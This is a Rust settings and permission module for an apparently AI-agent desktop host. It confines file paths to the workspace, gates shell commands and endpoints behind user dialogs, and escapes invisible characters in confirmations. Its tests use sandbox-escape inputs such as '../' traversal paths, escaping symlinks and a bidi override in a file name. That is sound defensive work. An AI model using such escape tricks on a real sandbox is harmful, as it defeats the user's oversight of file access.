//! Settings the host owns: the workspace folder and whether shell commands are allowed.
//!
//! The page can ask for a change, but it only takes effect after a choice the user makes in a system dialog. The settings
//! file lives in a folder next to the app's local data folder, outside the page's filesystem scope, and the workspace
//! file commands refuse any path inside it.
//!
//! This module depends only on std and serde, so its rules can be tested without a window: callers pass the dialogs in.

use std::collections::HashSet;
use std::path::{Component, Path, PathBuf};
use std::sync::{Mutex, MutexGuard};

const SETTINGS_FILE: &str = "settings.json";

/// The folders in a workspace where the page keeps its own records and may write directly. Every other change to the
/// workspace goes through a staged action (actions.rs).
const BOOKKEEPING_DIRS: [&str; 3] = [".pending-actions", ".undo-log", ".buildaharness"];
/// How much of a file a confirmation shows: its start and its end, and of a long line both ends.
const PREVIEW_HEAD_LINES: usize = 15;
const PREVIEW_TAIL_LINES: usize = 8;
const PREVIEW_LINE_CHARS: usize = 120;
/// How much of a one-line value (a path, a subject, an address) is shown.
const ONE_LINE_CHARS: usize = 200;
/// How many files an undo names, and of how many it shows the new content.
const UNDO_NAMED_FILES: usize = 30;
const UNDO_SHOWN_FILES: usize = 4;
const UNDO_SHOWN_LINES: usize = 6;

pub const DEFAULT_SHELL_TIMEOUT_MS: u64 = 30_000;
pub const MAX_SHELL_TIMEOUT_MS: u64 = 600_000;
/// A command longer than this cannot be shown in full in a system dialog, so it is not run.
const MAX_CONFIRM_CHARS: usize = 4_000;
const MAX_CONFIRM_LINES: usize = 40;

#[derive(Default, Clone, Debug, PartialEq, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct HostSettings {
  pub workspace_root: Option<String>,
  /// Set once the user has answered the question about a folder carried over from the page's own settings.
  pub workspace_decided: bool,
  pub shell_enabled: bool,
  /// The user confirmed that files may be written and changes undone without a question each time.
  pub unconfirmed_writes: bool,
  /// The user said no to that: not asked again until the setting is turned off and on.
  pub unconfirmed_writes_declined: bool,
  /// Origins (`scheme://host:port`) the user confirmed as their model endpoint or proxy.
  pub allowed_endpoints: Vec<String>,
  /// Mail servers (`account|host:port`) the user confirmed may receive that account's stored sign-in.
  pub mail_hosts: Vec<String>,
}

#[derive(Clone, Debug, PartialEq, serde::Serialize)]
pub struct WorkspaceInfo {
  pub root: String,
  /// False when `root` is the fallback folder rather than one the user chose.
  pub chosen: bool,
}

#[derive(Default)]
struct Inner {
  settings: HostSettings,
  /// A folder picked in Settings and not yet saved there.
  pending_pick: Option<String>,
  /// Folders picked for reading only, for this run of the app.
  read_folders: HashSet<PathBuf>,
  /// Questions the user answered "no" to in this run of the app: they are not asked again until it restarts.
  declined: HashSet<String>,
}

pub struct HostState {
  dir: PathBuf,
  inner: Mutex<Inner>,
  /// Held across a question to the user, so two calls never ask the same thing twice.
  decision: Mutex<()>,
}

fn lock<T>(mutex: &Mutex<T>) -> MutexGuard<'_, T> {
  mutex.lock().unwrap_or_else(|poisoned| poisoned.into_inner())
}

impl HostState {
  /// `dir` holds the settings file. A missing or unreadable file reads as the defaults: nothing chosen, shell off.
  pub fn load(dir: PathBuf) -> Result<Self, String> {
    std::fs::create_dir_all(&dir).map_err(|e| format!("Couldn't create the settings folder: {e}"))?;
    let settings = std::fs::read(dir.join(SETTINGS_FILE))
      .ok()
      .and_then(|bytes| serde_json::from_slice(&bytes).ok())
      .unwrap_or_default();
    Ok(Self { dir, inner: Mutex::new(Inner { settings, ..Inner::default() }), decision: Mutex::new(()) })
  }

  /// Writes the new settings to disk first and keeps them only if that worked.
  fn store(&self, inner: &mut Inner, settings: HostSettings) -> Result<(), String> {
    let fail = |e: std::io::Error| format!("Couldn't save the settings: {e}");
    std::fs::create_dir_all(&self.dir).map_err(fail)?;
    let temp = self.dir.join(format!("{SETTINGS_FILE}.tmp"));
    let bytes = serde_json::to_vec_pretty(&settings).map_err(|e| format!("Couldn't save the settings: {e}"))?;
    std::fs::write(&temp, bytes).map_err(fail)?;
    std::fs::rename(&temp, self.dir.join(SETTINGS_FILE)).map_err(fail)?;
    inner.settings = settings;
    Ok(())
  }

  pub fn set_pending_pick(&self, path: String) {
    lock(&self.inner).pending_pick = Some(path);
  }

  /// The workspace folder in force.
  pub fn workspace_root(&self, fallback: impl FnOnce() -> Result<String, String>) -> Result<String, String> {
    let chosen = lock(&self.inner).settings.workspace_root.clone();
    match chosen {
      Some(root) => Ok(root),
      None => fallback(),
    }
  }

  /// Settles the workspace folder given the one the page has in its settings (`requested`):
  /// - it is the folder just picked in Settings: it becomes the workspace;
  /// - nothing was ever decided (settings from an earlier version): `confirm` asks the user once;
  /// - otherwise `requested` is ignored.
  pub fn resolve_workspace(
    &self,
    requested: Option<&str>,
    fallback: impl FnOnce() -> Result<String, String>,
    confirm: impl FnOnce(&str) -> bool,
  ) -> Result<WorkspaceInfo, String> {
    let _deciding = lock(&self.decision);
    if let Some(requested) = requested.filter(|r| !r.is_empty()) {
      let (just_picked, undecided) = {
        let inner = lock(&self.inner);
        (
          inner.pending_pick.as_deref() == Some(requested),
          !inner.settings.workspace_decided && inner.settings.workspace_root.is_none(),
        )
      };
      // A folder that is not there now (an unplugged drive) is asked about again another time.
      let carried_over = !just_picked && undecided && Path::new(requested).is_absolute() && Path::new(requested).is_dir();
      if just_picked || carried_over {
        let accepted = just_picked || confirm(requested);
        let mut inner = lock(&self.inner);
        let mut settings = inner.settings.clone();
        settings.workspace_decided = true;
        if accepted {
          settings.workspace_root = Some(requested.to_string());
        }
        self.store(&mut inner, settings)?;
        inner.pending_pick = None;
      }
    }
    let chosen = lock(&self.inner).settings.workspace_root.clone();
    Ok(match chosen {
      Some(root) => WorkspaceInfo { root, chosen: true },
      None => WorkspaceInfo { root: fallback()?, chosen: false },
    })
  }

  pub fn endpoint_allowed(&self, origin: &str) -> bool {
    lock(&self.inner).settings.allowed_endpoints.iter().any(|o| o == origin)
  }

  /// Records `origin` as a model endpoint if `confirm` says so. A "no" holds until the app restarts.
  pub fn allow_endpoint(&self, origin: &str, confirm: impl FnOnce() -> bool) -> Result<bool, String> {
    self.remember(origin, |s| &mut s.allowed_endpoints, confirm)
  }

  /// Records that `account`'s stored sign-in may go to `server` (`host:port`), asking the first time.
  pub fn allow_mail_host(&self, account: &str, server: &str, confirm: impl FnOnce() -> bool) -> Result<bool, String> {
    self.remember(&format!("{account}|{server}"), |s| &mut s.mail_hosts, confirm)
  }

  fn remember(&self, entry: &str, list: fn(&mut HostSettings) -> &mut Vec<String>, confirm: impl FnOnce() -> bool) -> Result<bool, String> {
    // Held across the question, so calls that arrive together wait for one answer instead of each asking.
    let _deciding = lock(&self.decision);
    {
      let mut inner = lock(&self.inner);
      if list(&mut inner.settings).iter().any(|e| e == entry) {
        return Ok(true);
      }
      if inner.declined.contains(entry) {
        return Ok(false);
      }
    }
    let yes = confirm();
    let mut inner = lock(&self.inner);
    if !yes {
      inner.declined.insert(entry.to_string());
      return Ok(false);
    }
    let mut settings = inner.settings.clone();
    list(&mut settings).push(entry.to_string());
    self.store(&mut inner, settings)?;
    Ok(true)
  }

  pub fn shell_enabled(&self) -> bool {
    lock(&self.inner).settings.shell_enabled
  }

  /// Turning shell commands off is immediate; turning them on needs `confirm`. Returns the setting now in force.
  pub fn set_shell_enabled(&self, enabled: bool, confirm: impl FnOnce() -> bool) -> Result<bool, String> {
    let _deciding = lock(&self.decision);
    let current = self.shell_enabled();
    if enabled == current || (enabled && !confirm()) {
      return Ok(current);
    }
    let mut inner = lock(&self.inner);
    let mut settings = inner.settings.clone();
    settings.shell_enabled = enabled;
    self.store(&mut inner, settings)?;
    Ok(enabled)
  }

  pub fn writes_unconfirmed(&self) -> bool {
    lock(&self.inner).settings.unconfirmed_writes
  }

  /// Whether writes happen without a question. Asking again is immediate; stopping needs `confirm`. Returns what is in force.
  pub fn set_unconfirmed_writes(&self, skip: bool, confirm: impl FnOnce() -> bool) -> Result<bool, String> {
    let _deciding = lock(&self.decision);
    let current = lock(&self.inner).settings.clone();
    let mut settings = current.clone();
    if !skip {
      settings.unconfirmed_writes = false;
      settings.unconfirmed_writes_declined = false;
    } else if !settings.unconfirmed_writes && !settings.unconfirmed_writes_declined {
      let yes = confirm();
      settings.unconfirmed_writes = yes;
      settings.unconfirmed_writes_declined = !yes;
    }
    let result = settings.unconfirmed_writes;
    if settings != current {
      let mut inner = lock(&self.inner);
      let mut latest = inner.settings.clone();
      latest.unconfirmed_writes = settings.unconfirmed_writes;
      latest.unconfirmed_writes_declined = settings.unconfirmed_writes_declined;
      self.store(&mut inner, latest)?;
    }
    Ok(result)
  }

  /// The file a staged action names, resolved as the page resolves it (relative to `root`, `.` and `..` folded away), and
  /// then checked like any workspace path.
  pub fn authorize_action_path(&self, root: &str, requested: &str) -> Result<PathBuf, String> {
    let joined = Path::new(root).join(requested);
    let mut path = PathBuf::new();
    for part in joined.components() {
      match part {
        Component::CurDir => {}
        Component::ParentDir => {
          path.pop();
        }
        other => path.push(other),
      }
    }
    self.authorize_path(root, &path.to_string_lossy())
  }

  /// A path the page may write itself: inside one of the app's record folders in the workspace, links followed.
  pub fn authorize_record_path(&self, root: &str, path: &str) -> Result<PathBuf, String> {
    let target = self.authorize_path(root, path)?;
    let fail = |e: std::io::Error| format!("Couldn't check \"{path}\": {e}");
    let real_root = Path::new(root).canonicalize().map_err(fail)?;
    let real = nearest_existing_ancestor(&target).map_err(fail)?;
    let inside: Vec<String> = real
      .strip_prefix(&real_root)
      .map(|r| r.components().map(|c| c.as_os_str().to_string_lossy().to_lowercase()).collect())
      .unwrap_or_default();
    // With the home folder as workspace, this is the command line's settings and routines, which are not the page's.
    if inside.len() > 1 && inside[0] == ".buildaharness" && inside[1] == "personal-assistant" {
      return Err(format!("Path \"{path}\" is reserved by the app."));
    }
    let first = real.strip_prefix(&real_root).ok().and_then(|r| r.components().next());
    match first {
      Some(Component::Normal(name)) if BOOKKEEPING_DIRS.iter().any(|d| name == *d) => Ok(target),
      _ => Err(format!("Path \"{path}\" can only be changed through an approved action.")),
    }
  }

  /// A path a workspace command may touch: inside `root` and outside the settings folder.
  pub fn authorize_path(&self, root: &str, path: &str) -> Result<PathBuf, String> {
    let target = assert_within_workspace(root, path)?;
    std::fs::create_dir_all(&self.dir).map_err(|e| format!("Couldn't check \"{path}\": {e}"))?;
    if is_inside(&self.dir, &target) {
      return Err(format!("Path \"{path}\" is reserved by the app."));
    }
    Ok(target)
  }

  pub fn grant_read_folder(&self, folder: &str) {
    if let Ok(real) = Path::new(folder).canonicalize() {
      lock(&self.inner).read_folders.insert(real);
    }
  }

  /// A path inside a folder the user picked for reading during this run.
  pub fn authorize_read_path(&self, folder: &str, path: &str) -> Result<PathBuf, String> {
    let real = Path::new(folder).canonicalize().map_err(|e| format!("Couldn't resolve folder \"{folder}\": {e}"))?;
    if !lock(&self.inner).read_folders.contains(&real) {
      return Err(format!("Folder \"{folder}\" was not picked in this session."));
    }
    self.authorize_path(folder, path)
  }
}

/// True when `target` is `dir` or lies under it. Existing ancestors are compared by file identity, so another spelling of
/// the same folder (a symbolic link, a different letter case) is still recognised.
fn is_inside(dir: &Path, target: &Path) -> bool {
  #[cfg(unix)]
  {
    use std::os::unix::fs::MetadataExt;
    let Ok(protected) = std::fs::metadata(dir) else { return false };
    target
      .ancestors()
      .filter_map(|a| std::fs::metadata(a).ok())
      .any(|m| m.dev() == protected.dev() && m.ino() == protected.ino())
  }
  #[cfg(not(unix))]
  {
    let lower = |p: &Path| PathBuf::from(p.to_string_lossy().to_lowercase());
    let Ok(protected) = dir.canonicalize() else { return false };
    target.ancestors().filter_map(|a| a.canonicalize().ok()).any(|a| lower(&a) == lower(&protected))
  }
}

/// Resolves the nearest *existing* ancestor of `path` and canonicalizes it: `path` itself often does not exist yet
/// (a new file or folder). Mirrors file-tools.ts's realpathOfNearestExistingAncestor. A link whose target is missing is
/// an error, because writing through it would create the target wherever it points.
fn nearest_existing_ancestor(path: &Path) -> std::io::Result<PathBuf> {
  if path.exists() {
    return path.canonicalize();
  }
  if path.symlink_metadata().is_ok_and(|m| m.file_type().is_symlink()) {
    return Err(std::io::Error::new(std::io::ErrorKind::NotFound, "a symbolic link points to a missing target"));
  }
  match path.parent() {
    Some(parent) if parent != path => {
      let real_parent = nearest_existing_ancestor(parent)?;
      Ok(match path.file_name() {
        Some(name) => real_parent.join(name),
        None => real_parent,
      })
    }
    _ => Ok(path.to_path_buf()),
  }
}

/// Validates `path` resolves inside `workspace_root` (following symlinks on whichever prefix of it already exists).
/// Returns the path as given: I/O happens against it, this only decides whether it is allowed.
pub fn assert_within_workspace(workspace_root: &str, path: &str) -> Result<PathBuf, String> {
  let root = Path::new(workspace_root)
    .canonicalize()
    .map_err(|e| format!("Couldn't resolve workspace root \"{workspace_root}\": {e}"))?;
  let target = Path::new(path);
  // The JS side always hands over an already-normalized path. A ".." component is never legitimate
  // here, and when the tail of the path does not exist yet it would survive nearest_existing_ancestor
  // un-resolved (e.g. "<root>/new/../../x"), passing the starts_with check while landing outside.
  if target.components().any(|c| matches!(c, Component::ParentDir)) {
    return Err(format!("Path \"{path}\" contains a parent-directory component."));
  }
  let real_target = nearest_existing_ancestor(target).map_err(|e| format!("Couldn't resolve \"{path}\": {e}"))?;
  if real_target != root && !real_target.starts_with(&root) {
    return Err(format!("Path \"{path}\" resolves outside the workspace root."));
  }
  Ok(target.to_path_buf())
}

/// The directory a shell command runs in: an existing folder that resolves inside the workspace.
pub fn resolve_shell_cwd(root: &str, cwd: &str) -> Result<PathBuf, String> {
  let real_root = Path::new(root).canonicalize().map_err(|e| format!("Couldn't resolve workspace root \"{root}\": {e}"))?;
  let real_cwd = Path::new(cwd).canonicalize().map_err(|e| format!("Couldn't resolve directory \"{cwd}\": {e}"))?;
  if !Path::new(cwd).is_absolute() || !real_cwd.starts_with(&real_root) || !real_cwd.is_dir() {
    return Err(format!("Directory \"{cwd}\" is not a folder inside the workspace root."));
  }
  // cmd.exe cannot start in the `\\?\` form canonicalize returns on Windows.
  Ok(if cfg!(windows) { PathBuf::from(cwd) } else { real_cwd })
}

/// The workspace folder when none was chosen: `checkout` (a development build's own source folder), else a folder of the
/// app's own, made here. It sits next to the data folder, not inside it, so the page's filesystem scope does not cover it.
pub fn default_workspace(checkout: Option<PathBuf>, data_dir: &Path) -> Result<String, String> {
  let folder = match checkout {
    Some(folder) => folder,
    None => {
      let mut name = data_dir.file_name().unwrap_or_default().to_os_string();
      name.push(".workspace");
      let folder = data_dir.with_file_name(name);
      std::fs::create_dir_all(&folder).map_err(|e| format!("Couldn't create the workspace folder \"{}\": {e}", folder.display()))?;
      folder
    }
  };
  Ok(folder.to_string_lossy().to_string())
}

pub fn clamp_timeout_ms(requested: Option<u64>) -> u64 {
  requested.unwrap_or(DEFAULT_SHELL_TIMEOUT_MS).clamp(1, MAX_SHELL_TIMEOUT_MS)
}

/// Characters that are invisible or reorder text are written out, so the dialog shows what will really run.
pub fn visible(text: &str) -> String {
  let mut out = String::with_capacity(text.len());
  for c in text.chars() {
    let hidden = (c.is_control() && c != '\n' && c != '\t')
      || matches!(c, '\u{00ad}' | '\u{061c}' | '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}' | '\u{2060}'..='\u{2069}' | '\u{feff}');
    if hidden {
      out.extend(c.escape_unicode());
    } else {
      out.push(c);
    }
  }
  out
}

/// A value that has to stay on one line, such as a path or a subject: a line break in it would otherwise start what looks
/// like another part of the dialog. A long one keeps both ends and says how much is left out.
pub fn one_line(text: &str) -> String {
  clip(&visible(text).replace('\n', "\\n").replace('\t', "\\t"), ONE_LINE_CHARS).0
}

/// `text` cut to about `max` characters, keeping its start and its end, and how many characters were left out.
fn clip(text: &str, max: usize) -> (String, usize) {
  let total = text.chars().count();
  if total <= max {
    return (text.to_string(), 0);
  }
  let tail = max / 4;
  let head: String = text.chars().take(max - tail).collect();
  let end: String = text.chars().skip(total - tail).collect();
  let cut = total - max;
  (format!("{head} … [{cut} characters not shown] … {end}"), cut)
}

/// The text of the confirmation shown before a command runs. The directory comes first, so a long command cannot push it
/// out of view.
pub fn shell_confirmation_message(command: &str, directory: &str) -> Result<String, String> {
  if command.chars().count() > MAX_CONFIRM_CHARS || command.lines().count() > MAX_CONFIRM_LINES {
    return Err(format!(
      "The command was not run: it is too long to show in full for confirmation (limit {MAX_CONFIRM_CHARS} characters, {MAX_CONFIRM_LINES} lines)."
    ));
  }
  Ok(format!("Directory:\n{}\n\nCommand:\n{}", one_line(directory), visible(command)))
}

/// The start and end of `text` as a dialog can show it, each line marked with `| ` so that none reads as part of the
/// dialog. When anything is left out, the first line says so and how much.
pub(crate) fn preview(text: &str) -> String {
  preview_lines(text, PREVIEW_HEAD_LINES, PREVIEW_TAIL_LINES)
}

fn preview_lines(text: &str, head: usize, tail: usize) -> String {
  let lines: Vec<&str> = text.lines().collect();
  let skipped = lines.len().saturating_sub(head + tail);
  let mut cut = 0;
  let mut out = Vec::new();
  for (n, line) in lines.iter().enumerate() {
    if skipped > 0 && n >= head && n < head + skipped {
      if n == head {
        out.push(format!("[… {skipped} lines NOT SHOWN here …]"));
      }
      continue;
    }
    let (shown, left) = clip(line, PREVIEW_LINE_CHARS);
    cut += left;
    out.push(format!("| {}", visible(&shown)));
  }
  if skipped > 0 || cut > 0 {
    out.insert(0, format!("NOT ALL IS SHOWN: {skipped} lines and {cut} characters of long lines are left out."));
  }
  out.join("\n")
}

/// True for a file that programs may run by themselves later: anything hidden (`.git/hooks`, `.zshrc`, `.claude`,
/// `.mcp.json`, `.husky`) and the folders the system starts programs from. It is asked about even when files may be
/// written without asking. Both the path as named and where its links lead are looked at.
pub fn runs_code_later(root: &str, target: &Path) -> bool {
  let risky = |base: &Path, path: &Path| {
    path.strip_prefix(base).unwrap_or(path).components().any(|c| match c {
      Component::Normal(name) => {
        let name = name.to_string_lossy().to_lowercase();
        name.starts_with('.') || ["launchagents", "launchdaemons", "startup"].contains(&name.as_str())
      }
      _ => false,
    })
  };
  match (Path::new(root).canonicalize(), nearest_existing_ancestor(target)) {
    (Ok(real_root), Ok(real)) => risky(Path::new(root), target) || risky(&real_root, &real),
    _ => true,
  }
}

/// The question before a file is written. `existing` is None for a new file, and the line count of the file it replaces
/// where that file reads as text.
pub fn write_confirmation_message(root: &str, path: &str, existing: Option<Option<usize>>, content: &str) -> String {
  let kind = match existing {
    None => "new file".to_string(),
    Some(None) => "replaces the current file".to_string(),
    Some(Some(lines)) => format!("replaces the current file of {lines} lines"),
  };
  format!(
    "File:\n{}\n({kind})\n\nWorkspace:\n{}\n\nNew content ({} lines, {} characters):\n{}",
    one_line(path),
    one_line(root),
    content.lines().count(),
    content.chars().count(),
    preview(content)
  )
}

/// The question before an undo: which files are put back, with what, and which are deleted. `restore` is (path, content).
pub fn revert_confirmation_message(root: &str, restore: &[(String, String)], remove: &[String]) -> String {
  let mut parts = vec![format!("Workspace:\n{}", one_line(root))];
  let names = |files: Vec<&String>| {
    let mut out: Vec<String> = files.iter().take(UNDO_NAMED_FILES).map(|f| one_line(f)).collect();
    if files.len() > UNDO_NAMED_FILES {
      out.push(format!("[… {} more files NOT SHOWN …]", files.len() - UNDO_NAMED_FILES));
    }
    out.join("\n")
  };
  if !remove.is_empty() {
    parts.push(format!("Delete {} file(s):\n{}", remove.len(), names(remove.iter().collect())));
  }
  if !restore.is_empty() {
    parts.push(format!("Put back the earlier content of {} file(s):\n{}", restore.len(), names(restore.iter().map(|(p, _)| p).collect())));
    for (path, content) in restore.iter().take(UNDO_SHOWN_FILES) {
      parts.push(format!(
        "{} becomes ({} lines, {} characters):\n{}",
        one_line(path),
        content.lines().count(),
        content.chars().count(),
        preview_lines(content, UNDO_SHOWN_LINES, UNDO_SHOWN_LINES / 2)
      ));
    }
    if restore.len() > UNDO_SHOWN_FILES {
      parts.push(format!("NOT SHOWN: the new content of {} more file(s).", restore.len() - UNDO_SHOWN_FILES));
    }
  }
  parts.join("\n\n")
}

#[cfg(test)]
mod tests {
  use super::*;
  use std::fs;

  /// A fresh folder holding `workspace/` and `outside/`.
  fn scratch(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("host-settings-{name}-{}", std::process::id()));
    fs::remove_dir_all(&dir).ok();
    fs::create_dir_all(dir.join("workspace")).unwrap();
    fs::create_dir_all(dir.join("outside")).unwrap();
    dir
  }

  fn text(path: PathBuf) -> String {
    path.to_str().unwrap().to_string()
  }

  fn fallback() -> Result<String, String> {
    Ok("/fallback".to_string())
  }

  fn never(_: &str) -> bool {
    panic!("the user must not be asked here")
  }

  #[test]
  fn a_carried_over_folder_is_confirmed_once_and_then_kept() {
    let dir = scratch("migrate");
    let old = text(dir.join("workspace"));
    let state = HostState::load(dir.join("host")).unwrap();
    let mut asked = String::new();
    let info = state.resolve_workspace(Some(&old), fallback, |p| { asked = p.to_string(); true }).unwrap();
    assert_eq!(asked, old);
    assert_eq!(info, WorkspaceInfo { root: old.clone(), chosen: true });

    // After a restart, and whatever the page asks for, the stored folder stays and nothing is asked.
    let state = HostState::load(dir.join("host")).unwrap();
    let other = text(dir.join("outside"));
    assert_eq!(state.resolve_workspace(Some(&other), fallback, never).unwrap().root, old);
    assert_eq!(state.resolve_workspace(None, fallback, never).unwrap().root, old);
    assert_eq!(state.workspace_root(fallback).unwrap(), old);
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn a_declined_folder_is_not_asked_about_again() {
    let dir = scratch("declined");
    let old = text(dir.join("workspace"));
    let state = HostState::load(dir.join("host")).unwrap();
    let info = state.resolve_workspace(Some(&old), fallback, |_| false).unwrap();
    assert_eq!(info, WorkspaceInfo { root: "/fallback".into(), chosen: false });
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(!state.resolve_workspace(Some(&old), fallback, never).unwrap().chosen);
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn a_missing_or_relative_folder_is_neither_asked_about_nor_recorded() {
    let dir = scratch("missing");
    let gone = text(dir.join("unplugged"));
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(!state.resolve_workspace(Some(&gone), fallback, never).unwrap().chosen);
    assert!(!state.resolve_workspace(Some("."), fallback, never).unwrap().chosen);
    fs::create_dir_all(&gone).unwrap();
    assert!(state.resolve_workspace(Some(&gone), fallback, |_| true).unwrap().chosen);
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn a_folder_picked_in_settings_applies_when_saved_without_a_second_question() {
    let dir = scratch("pick");
    let (first, second) = (text(dir.join("workspace")), text(dir.join("outside")));
    let state = HostState::load(dir.join("host")).unwrap();
    state.set_pending_pick(first.clone());
    // Picked but not saved: the page still asks for nothing.
    assert!(!state.resolve_workspace(None, fallback, never).unwrap().chosen);
    assert_eq!(state.resolve_workspace(Some(&first), fallback, never).unwrap().root, first);
    // A folder that was never picked does not replace it; a newly picked one does.
    assert_eq!(state.resolve_workspace(Some(&second), fallback, never).unwrap().root, first);
    state.set_pending_pick(second.clone());
    assert_eq!(state.resolve_workspace(Some(&second), fallback, never).unwrap().root, second);
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn shell_is_off_by_default_needs_confirmation_to_turn_on_and_none_to_turn_off() {
    let dir = scratch("shell");
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(!state.shell_enabled());
    assert!(!state.set_shell_enabled(true, || false).unwrap());
    assert!(state.set_shell_enabled(true, || true).unwrap());
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(state.shell_enabled());
    assert!(state.set_shell_enabled(true, || panic!("already on")).unwrap());
    assert!(!state.set_shell_enabled(false, || panic!("turning off asks nothing")).unwrap());
    assert!(!HostState::load(dir.join("host")).unwrap().shell_enabled());
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn an_unreadable_settings_file_reads_as_the_defaults() {
    let dir = scratch("corrupt");
    fs::create_dir_all(dir.join("host")).unwrap();
    fs::write(dir.join("host").join(SETTINGS_FILE), "{ half").unwrap();
    assert!(!HostState::load(dir.join("host")).unwrap().shell_enabled());
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn the_settings_folder_is_out_of_reach_even_inside_the_workspace() {
    let dir = scratch("reserved");
    let root = text(dir.clone());
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(state.authorize_path(&root, &text(dir.join("workspace/a.txt"))).is_ok());
    assert!(state.authorize_path(&root, &text(dir.join("host"))).is_err());
    assert!(state.authorize_path(&root, &text(dir.join("host").join(SETTINGS_FILE))).is_err());
    assert!(state.authorize_path(&root, &text(dir.join("host/new/deeper"))).is_err());
    #[cfg(unix)]
    {
      std::os::unix::fs::symlink(dir.join("host"), dir.join("alias")).unwrap();
      assert!(state.authorize_path(&root, &text(dir.join("alias").join(SETTINGS_FILE))).is_err());
    }
    fs::remove_dir_all(&dir).ok();
  }

  #[cfg(unix)]
  #[test]
  fn a_link_to_a_missing_target_is_refused() {
    let dir = scratch("dangling");
    let root = text(dir.join("workspace"));
    std::os::unix::fs::symlink(dir.join("outside/not-there"), dir.join("workspace/link")).unwrap();
    assert!(assert_within_workspace(&root, &text(dir.join("workspace/link"))).is_err());
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn only_picked_folders_can_be_read_and_only_inside_them() {
    let dir = scratch("read");
    let picked = text(dir.join("outside"));
    let state = HostState::load(dir.join("host")).unwrap();
    let file = text(dir.join("outside/a.txt"));
    assert!(state.authorize_read_path(&picked, &file).is_err());
    state.grant_read_folder(&picked);
    assert!(state.authorize_read_path(&picked, &file).is_ok());
    assert!(state.authorize_read_path(&picked, &text(dir.join("workspace/a.txt"))).is_err());
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn a_command_directory_must_be_a_folder_inside_the_workspace() {
    let dir = scratch("cwd");
    let root = text(dir.join("workspace"));
    fs::create_dir_all(dir.join("workspace/sub")).unwrap();
    fs::write(dir.join("workspace/file"), "x").unwrap();
    assert!(resolve_shell_cwd(&root, &root).is_ok());
    assert!(resolve_shell_cwd(&root, &text(dir.join("workspace/sub"))).is_ok());
    for refused in ["outside", "workspace/file", "workspace/nope", "workspace/../outside"] {
      assert!(resolve_shell_cwd(&root, &text(dir.join(refused))).is_err(), "{refused}");
    }
    assert!(resolve_shell_cwd(&root, ".").is_err());
    #[cfg(unix)]
    {
      std::os::unix::fs::symlink(dir.join("outside"), dir.join("workspace/out")).unwrap();
      assert!(resolve_shell_cwd(&root, &text(dir.join("workspace/out"))).is_err());
    }
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn an_endpoint_is_remembered_only_after_a_yes_and_a_no_holds_for_the_run() {
    let dir = scratch("endpoint");
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(!state.allow_endpoint("http://localhost:8787", || false).unwrap());
    assert!(!state.allow_endpoint("http://localhost:8787", || panic!("already answered")).unwrap());
    assert!(!state.endpoint_allowed("http://localhost:8787"));
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(state.allow_endpoint("http://localhost:8787", || true).unwrap());
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(state.endpoint_allowed("http://localhost:8787"));
    assert!(!state.endpoint_allowed("http://localhost:8788"));
    assert!(state.allow_endpoint("http://localhost:8787", || panic!("already allowed")).unwrap());
    assert!(state.allow_mail_host("a", "imap.example.org:993", || true).unwrap());
    assert!(!state.allow_mail_host("b", "imap.example.org:993", || false).unwrap());
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn the_page_writes_only_its_own_record_folders() {
    let dir = scratch("records");
    let root = text(dir.join("workspace"));
    let state = HostState::load(dir.join("host")).unwrap();
    let at = |p: &str| text(dir.join("workspace").join(p));
    for ok in [".pending-actions", ".pending-actions/a.json", ".undo-log/b.json", ".buildaharness/plans/s.plan.json"] {
      assert!(state.authorize_record_path(&root, &at(ok)).is_ok(), "{ok}");
    }
    for refused in ["a.txt", "src/main.rs", ".git/config", ".pending-actionsx/a", "sub/.undo-log/a"] {
      assert!(state.authorize_record_path(&root, &at(refused)).is_err(), "{refused}");
    }
    assert!(state.authorize_record_path(&root, &root).is_err());
    assert!(state.authorize_record_path(&root, &at(".undo-log/../a.txt")).is_err());
    #[cfg(unix)]
    {
      fs::create_dir_all(dir.join("workspace/src")).unwrap();
      std::os::unix::fs::symlink(dir.join("workspace/src"), dir.join("workspace/.undo-log")).unwrap();
      assert!(state.authorize_record_path(&root, &at(".undo-log/a.rs")).is_err());
    }
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn writing_without_asking_is_confirmed_once_and_a_no_holds_until_turned_off() {
    let dir = scratch("unconfirmed");
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(!state.set_unconfirmed_writes(true, || false).unwrap());
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(!state.set_unconfirmed_writes(true, || panic!("already answered")).unwrap());
    assert!(!state.set_unconfirmed_writes(false, || panic!("turning off asks nothing")).unwrap());
    assert!(state.set_unconfirmed_writes(true, || true).unwrap());
    let state = HostState::load(dir.join("host")).unwrap();
    assert!(state.writes_unconfirmed());
    assert!(!state.set_unconfirmed_writes(false, || panic!("turning off asks nothing")).unwrap());
    fs::remove_dir_all(&dir).ok();
  }

  #[test]
  fn a_write_confirmation_shows_the_start_of_the_content_and_says_what_it_leaves_out() {
    let content = (1..=40).map(|n| format!("line {n}")).collect::<Vec<_>>().join("\n");
    let message = write_confirmation_message("/w", "/w/a\u{202e}b", None, &content);
    assert!(message.contains("a\\u{202e}b"), "{message}");
    assert!(message.contains("40 lines") && message.contains("| line 15\n[… 17 lines NOT SHOWN here …]\n| line 33") && !message.contains("line 16\n") && message.contains("| line 40"), "{message}");
    assert!(preview(&"x".repeat(500)).contains("380 characters not shown"));
  }

  #[test]
  fn without_a_checkout_the_default_workspace_is_the_apps_own_folder_beside_its_data() {
    let dir = scratch("default-workspace");
